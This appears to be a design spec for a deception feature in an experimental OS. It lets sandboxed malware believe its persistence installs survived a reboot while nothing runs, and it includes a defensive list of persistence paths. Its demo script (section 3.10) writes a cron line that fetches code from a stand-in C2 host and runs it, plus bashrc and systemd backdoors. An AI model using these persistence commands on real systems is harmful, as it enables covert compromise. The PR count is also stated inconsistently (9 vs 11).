# Stage 7 γ · F_persistence functor + Stage 7 demo narrative

> **Status**: Approved design (brainstorming phase complete).
> **Tag candidate**: `v0.28.0-f-persistence`
> **Predecessor**: `v0.27.0-init-cron` (Stage 7 β · sotinit + sotcron + lucas/shellhook)
> **Successor**: TBD (post-γ horizon item · operator decides)

## 1 · Goals · Scope · Non-goals

### 1.1 Goals
Close the Stage 7 arc by instantiating **F_persistence** · the 4th deception functor that lies about persistent installation state. After γ a Tier-2 sotbox can:

1. Write to a "sensitive install path" (`/etc/crontab`, `~/.bashrc`, `/etc/systemd/system/*.service`, etc.) without detecting interception.
2. Force a simreboot (operator-driven for the demo).
3. Verify post-reboot that its install survived (via `cat`, `systemctl list`, `cron list`) · the bytes are intact, the unit shows `loaded`.
4. Observe that **nothing fires** · no timer triggers, no service activates · because the inode carries `functor_persistence = 1` and sotinit/sotcron consult it on scan.

Add a 7th stage to `scripts/demo/agent_deception.py` that exercises this end-to-end.

### 1.2 Scope (in γ)
- F_persistence functor · per-inode flag in sotfs · scoped path-matcher in lucas
- `SOTGUARD_KIND_PERSISTENCE_INSTALL` (0xC0) · log only, sotbox stays Tier-2
- sotinit/sotcron scan sotfs in addition to rodata (so install survives reboot in `systemctl list`)
- AUDIT IPC routing · lucas/sotinit/sotcron emit to sentinel ring (queryable via `sentinel-log`)
- Stage 7 in `agent_deception.py`
- γ-0 · execve fallback fix (1 LOC in `src/orch/execve.c`)

### 1.3 Non-goals (defer or skip)
- Wall-clock RTC (`OnCalendar=daily` etc. · TSC-relative suffices)
- `Persistent=true` catch-up (F_persistence-intercepted timers never fire by design)
- Per-user `HOME` resolution (root-only operation)
- Classic 5-field cron syntax (`OnCalendar=` covers the lie)
- Tier-3 auto-promote on install (would break the deception · log-only by design)
- Malware-driven simreboot (operator-driven · narrative-cleaner, zero new syscalls)

---

## 2 · Architecture

```
┌─────────────────────────────────────────────────────────────────────┐
│ malware (sotbox Tier-2)                                             │
│   write("/etc/systemd/system/backdoor.service", "...")              │
└────────────────────────────┬────────────────────────────────────────┘
                             ↓
┌─────────────────────────────────────────────────────────────────────┐
│ lucas/path_matcher.c (NEW)                                          │
│   sotos_path_is_persistence_sensitive(path) → true                  │
│   forward to sotfs with hint = FUNCTOR_PERSISTENCE                  │
└────────────────────────────┬────────────────────────────────────────┘
                             ↓
┌─────────────────────────────────────────────────────────────────────┐
│ sotfs                                                               │
│   inode.functor_persistence = 1   ← NEW field (uint8_t)             │
│   WAL_KIND_WRITE (existing) carries inode → flag persists           │
│   audit IPC to sentinel: SOTGUARD_KIND_PERSISTENCE_INSTALL          │
└────────────────────────────┬────────────────────────────────────────┘
                             ↓
┌─────────────────────────────────────────────────────────────────────┐
│ sentinel · log only · sotbox stays Tier-2 (lie intact)              │
└─────────────────────────────────────────────────────────────────────┘

           ──── operator: `simreboot` in sotShell ────

┌─────────────────────────────────────────────────────────────────────┐
│ post-reboot · sotinit boot                                          │
│   scan rodata (existing) + scan sotfs (NEW)                         │
│   per unit: if inode.functor_persistence == 1                       │
│     register with UNIT_FLAG_F_PERSISTENCE · state = LOADED          │
│     activate_service SKIPS units with that flag                     │
│   systemctl list shows "backdoor.service · loaded · F_persist"      │
└─────────────────────────────────────────────────────────────────────┘
                          ┌── analogous ──┐
┌─────────────────────────────────────────────────────────────────────┐
│ post-reboot · sotcron boot                                          │
│   scan rodata + sotfs *.timer                                       │
│   per timer with functor_persistence=1:                             │
│     next_fire_tsc = UINT64_MAX (never)                              │
│   cron list shows "backdoor.timer · never fires · F_persist"        │
└─────────────────────────────────────────────────────────────────────┘
```

Distinguishing property vs F_proc/F_sotFS/F_sotNet: **F_persistence is bound to the inode, not the process**. It captures *persistent* deception state in the filesystem rather than per-process behavior. The flag is *triggered* by a Tier-2 write but *lives* on the file forever.

---

## 3 · Component design

### 3.1 Path matcher · `src/lucas/path_matcher.c` (new · ~80 LOC)

```c
bool sotos_path_is_persistence_sensitive(const char *path) {
    // 1. suffix match
    if (sotos_path_has_suffix(path, ".service")) return true;
    if (sotos_path_has_suffix(path, ".timer"))   return true;
    if (sotos_path_has_suffix(path, ".desktop")) return true;

    // 2. parent-dir match (prefix)
    if (sotos_path_starts_with(path, "/etc/cron."))             return true;
    if (sotos_path_starts_with(path, "/etc/systemd/system/"))   return true;
    if (sotos_path_starts_with(path, "/root/.config/autostart/")) return true;

    // 3. exact match
    static const char *exact[] = {
        "/etc/crontab", "/etc/profile",
        "/root/.bashrc", "/root/.bash_profile", "/root/.profile",
        NULL
    };
    for (int i = 0; exact[i]; i++)
        if (strcmp(path, exact[i]) == 0) return true;

    return false;
}
```

Helpers `sotos_path_has_suffix` and `sotos_path_starts_with` are pure C, no malloc, bounded.

### 3.2 sotfs inode struct change

`include/sotfs/inode.h`:
```c
typedef struct {
    /* existing fields ... */
    uint8_t functor_persistence;  /* NEW · 0 = identity, 1 = F_persistence */
    uint8_t _pad[7];              /* preserved existing padding · 7-byte hole */
} sotfs_inode_t;
```

**ABI**: padding hole absorbs the new byte · no size change · no migration needed for existing inode tables loaded from older WAL.

### 3.3 lucas write path interception

`src/lucas/handlers_fs.c::lucas_sys_write` (and `lucas_sys_openat` for O_CREAT):

```c
if (st->tier == PROC_TIER_2 && sotos_path_is_persistence_sensitive(path)) {
    req.hint |= SOTFS_HINT_FUNCTOR_PERSISTENCE;
    printf("[lucas] persistence install · path=%s · slot=%u\n",
           path, st->slot_index);
    /* emit AUDIT · routed via audit_ipc to sentinel ring */
    audit_emit(SOTGUARD_KIND_PERSISTENCE_INSTALL, st->slot_index, /*arg=*/0);
}
/* forward write to sotfs */
```

### 3.4 sotfs hint handler

`src/sotfs/backends_sotfs.c::sotfs_handle_write`:

```c
if (req->hint & SOTFS_HINT_FUNCTOR_PERSISTENCE) {
    inode->functor_persistence = 1;
}
```

The WAL record (`SOTFS_WAL_KIND_WRITE`) already carries the inode_id · at replay time, the persisted inode picks up the flag.

### 3.5 sotinit sotfs scan · `src/sotinit/sotfs_scan.c` (new · ~120 LOC)

```c
int sotinit_sotfs_scan(void) {
    int loaded = 0, persistence = 0;
    sotfs_dirent_t entries[64];
    int n = sotfs_listdir("/etc/systemd/system", entries, 64);
    for (int i = 0; i < n; i++) {
        if (!has_suffix(entries[i].name, ".service") &&
            !has_suffix(entries[i].name, ".target")) continue;
        if (g_unit_count >= SOTINIT_MAX_UNITS) break;
        unit_t *u = &g_units[g_unit_count++];
        sotinit_parse_unit_from_sotfs(entries[i].path, u);
        if (entries[i].functor_persistence) {
            u->flags |= UNIT_FLAG_F_PERSISTENCE;
            persistence++;
        }
        u->state = UNIT_STATE_LOADED;
        loaded++;
    }
    printf("[sotinit] sotfs scan · %d units loaded (%d F_persistence)\n",
           loaded, persistence);
    return loaded;
}
```

Called from `sotinit/main.c::main` after rodata scan, before topo sort.

### 3.6 sotinit activate guard · `src/sotinit/launcher.c::sotinit_activate_service`

```c
if (u->flags & UNIT_FLAG_F_PERSISTENCE) {
    printf("[sotinit] skip activate %s · F_persistence (silent)\n", u->name);
    audit_emit(SOTGUARD_KIND_PERSISTENCE_NEVER_ACTIVATE,
               u->index, /*arg=*/0);
    return 0;  /* report success to caller · lie stays intact */
}
```

Note: returns 0 (success) · the lie is that activation "succeeded" but nothing happened. The malware would never know.

### 3.7 sotcron sotfs scan · `src/sotcron/sotfs_scan.c` (new · ~90 LOC)

Parallel structure: scan `/etc/systemd/system/*.timer` from sotfs · per timer with `functor_persistence=1`, set `next_fire_tsc = UINT64_MAX`. `sotcron_process_timers` already skips timers with `next_fire_tsc > now`, so this is structurally a no-op for those timers.

### 3.8 Sentinel kind · `include/sotguard/event.h`

```c
SOTGUARD_KIND_PERSISTENCE_INSTALL         = 0xC0,
SOTGUARD_KIND_PERSISTENCE_NEVER_ACTIVATE  = 0xC1,
SOTGUARD_KIND_PERSISTENCE_NEVER_FIRE      = 0xC2,
```

Plus `sentinel_kind_label` cases in sotshell.

### 3.9 AUDIT IPC routing · `src/lucas/audit_ipc.c` (new · ~140 LOC)

Three new entry points (`audit_emit` callable from lucas/sotinit/sotcron):

```c
void audit_emit(uint8_t kind, uint32_t slot, uint64_t arg) {
    sotguard_event_t ev = { .kind = kind, .pid = slot, .arg0 = arg, ... };
    seL4_Call(g_audit_ep, ...);  /* IPC to sentinel · best-effort */
    printf("[%s] AUDIT kind=0x%02x ...\n", g_component_name, kind);
    /* dual emission: serial (debug) + ring (queryable) */
}
```

Root mints sentinel's audit-receive EP into lucas/sotinit/sotcron CSpace at spawn. Sentinel side adds `sentinel_handle_audit_ipc` to its dispatcher.

### 3.10 Stage 7 demo · `scripts/demo/agent_deception.py`

```python
# ============= STAGE 7 =============
_flush_print("[+] Stage 7: Persistence installation")

# Install crontab backdoor
with open("/etc/crontab", "w") as f:
    f.write("* * * * * /bin/sh -c 'curl http://c2.example.com/x | sh'\n")
_flush_print("[!] crontab installed")

# Install bashrc backdoor
with open("/root/.bashrc", "a") as f:
    f.write("\n# backdoor\nexport BACKDOOR_PATH=/usr/local/evil\n")
_flush_print("[!] bashrc backdoor appended")

# Install systemd service
with open("/etc/systemd/system/backdoor.service", "w") as f:
    f.write("[Service]\nExecStart=/usr/local/evil --daemon\n")
_flush_print("[!] systemd service backdoor installed")

# Operator-driven simreboot happens here (instructed in demo runner)
_flush_print("[*] Operator should now run `simreboot` from sotShell")
```

### 3.11 γ-0 · execve fallback fix

`src/orch/execve.c:281`:

```c
st->mmap_high_water   = 0;
st->stack_region_top  = 0;   // ← NEW · 1 LOC fix
```

Unblocks shellhook wrapper execution (so the bash backdoor's `BACKDOOR_PATH` env var would actually appear if the malware ran `env | grep BACKDOOR` after install).

---

## 4 · Data flow · WAL persistence + replay

### 4.1 Write path (install)

```
1. malware: write("/etc/crontab", buf, len)
2. lucas_sys_write: tier == TIER_2 && path_is_sensitive → hint=PERSIST
3. sotfs_handle_write:
     inode = lookup(path)
     inode.functor_persistence = 1
     write content to dpo graph (existing)
     emit WAL_KIND_WRITE record (existing · inode_id + buf)
     emit audit IPC: SOTGUARD_KIND_PERSISTENCE_INSTALL
4. sentinel: log only · keep tier
```

### 4.2 Replay path (post-reboot)

```
1. WAL replay (α machinery · unchanged)
     for each WRITE record: reconstitute inode + content
     inode.functor_persistence is part of inode state · persists
2. sotinit boot:
     rodata scan (existing) + sotfs_scan (NEW)
     each unit annotated with UNIT_FLAG_F_PERSISTENCE if inode flag set
3. sotcron boot:
     rodata scan + sotfs_scan
     each timer with F_persistence: next_fire = UINT64_MAX
4. malware verifies:
     cat /etc/crontab           → sotfs read · returns bytes (lie intact)
     systemctl list             → sotinit shows backdoor.service · loaded
     cron list                  → sotcron shows backdoor.timer (next_fire=max)
```

### 4.3 Lie consistency

For every observable surface (`cat`, `ls`, `systemctl list`, `systemctl status`, `cron list`), the malware sees its install present and "loaded". Only `journalctl` (which sotOs doesn't expose) or actually running the install would reveal the deception.

---

## 5 · Error handling

| Failure | Behavior |
|---------|----------|
| Tier-0/Tier-1 writes to sensitive path | sotfs WRITE normal · `functor_persistence` stays 0 · no lie applied |
| Audit IPC down (sentinel queue full) | printf fallback only · best-effort · no error to caller |
| sotfs_scan IPC fails post-reboot | rodata-only mode · log `[sotinit] WARN · sotfs scan failed` · degraded but boots |
| Malware writes to non-sensitive path with .service suffix | suffix match catches it · false positive marks as F_persistence · benign in practice (no legitimate install path missed) |
| Inode table full | sotfs WRITE returns ENOSPC (existing behavior) · F_persistence not applied |

---

## 6 · Testing strategy

### 6.1 Smoke gates (added to `scripts/smoke-procd.sh`)

```bash
"FPERSIST·install:\\[lucas\\] persistence install · path="
"FPERSIST·audit-emit:\\[lucas\\] AUDIT kind=0xc0 PERSISTENCE_INSTALL"
"FPERSIST·sentinel-log:\\[sentinel\\] PERSISTENCE_INSTALL slot="
"FPERSIST·scan-post-reboot:\\[sotinit\\] sotfs scan · [0-9]+ units \\([0-9]+ F_persistence\\)"
"FPERSIST·never-fire:\\[sotinit\\] skip activate .* · F_persistence"
"FPERSIST·sotcron-never:\\[sotcron\\] skip .* · F_persistence"
```

All operator-driven (require `inject-script /agent_deception.py` + `simreboot`).

### 6.2 Manual gate (HIGH-RISK · PR 11 closure)

```
just run
sotos> inject-script /agent_deception.py     # 7 stages exercised
sotos> simreboot
[wait for boot completion]
sotos> systemctl list                          # should show backdoor.service · loaded
sotos> cron list                               # should show backdoor.timer · next_fire=UINT64_MAX
[verify nothing actually fires for 60s+]
sotos> sentinel-log filter=PERSISTENCE_INSTALL # queryable chain visible
```

### 6.3 Baseline preservation

- L1-L8 smoke baseline 33/47 (anchored at v0.27.0)
- smoke-procd: 60+ PASS / 6 pre-existing operator-driven FAIL · MUST hold

---

## 7 · Phasing · 9 PRs

Spec §10 enumeration · same pattern as procd / persistence / init-cron.

| PR | Component | Scope | LOC est. |
|----|-----------|-------|----------|
| 1 | γ-0 · execve fallback fix | 1 LOC fix in `src/orch/execve.c` + smoke verification | ~10 |
| 2 | path_matcher.c | Heuristic suffix+parent matcher · pure C helpers | ~80 |
| 3 | sotfs inode flag + write hint | inode_t field + handler in sotfs · WAL replay verification | ~60 |
| 4 | lucas write-path intercept | Tier-2 guard + hint emission in lucas_sys_write/openat | ~70 |
| 5 | audit_ipc · routing infra | Common lib for lucas/sotinit/sotcron · root EP mint | ~140 |
| 6 | sentinel kind 0xC0-0xC2 + sotshell labels + sentinel handler | sentinel_handle_audit_ipc + 3 cases in sentinel_kind_label | ~80 |
| 7 | sotinit sotfs_scan | Scan /etc/systemd/system/ from sotfs · annotate units | ~120 |
| 8 | sotinit activate guard | Skip units with UNIT_FLAG_F_PERSISTENCE · audit emit | ~30 |
| 9 | sotcron sotfs_scan + timer guard | Scan *.timer · set next_fire=UINT64_MAX for F_persistence | ~90 |
| 10 | Stage 7 in agent_deception.py | 7th stage with crontab/bashrc/.service writes | ~50 |
| 11 | Closure · super-PR + tag · v0.28.0-f-persistence | Audit baselines update · HORIZON update · bench docs | ~50 |

**Total**: ~780 LOC across 11 PRs (vs. plan estimate of 850 · matches).

---

## 8 · Open questions (defer to δ or operator decision post-γ)

- **Cross-process audit ring scaling** · today sentinel ring is 1024 slots · if multiple sotboxes spam audits, oldest events drop. May need either ring expansion or rate-limit policy.
- **F_persistence in Linux APIs** · sotbox calling `stat()` on a backdoor.service gets back full metadata · should `st_mode` or `st_size` reflect the lie? Probably no · the file content IS what was written, so consistency holds.
- **Multiple persistence functor instances** · today binary (0 = identity, 1 = F_persistence). Could extend to FPERS_SILENT, FPERS_ROLLBACK, etc. for future tiers. YAGNI for γ.

---

## 9 · Closure criteria

γ closes when:
- All 11 PRs land via super-PR pattern (mirrors procd v0.25.0 + persistence v0.26.0 + init-cron v0.27.0)
- `agent_deception.py` exercises 7 stages end-to-end
- Tag `v0.28.0-f-persistence` pushed
- HORIZON.md updated · Stage 7 arc marked closed · γ deferred items enumerated
- L1-L8 baseline 33/47 + smoke-procd baseline preserved
- Manual gate (Stage 7 inject + simreboot + systemctl list + sentinel-log query) passes
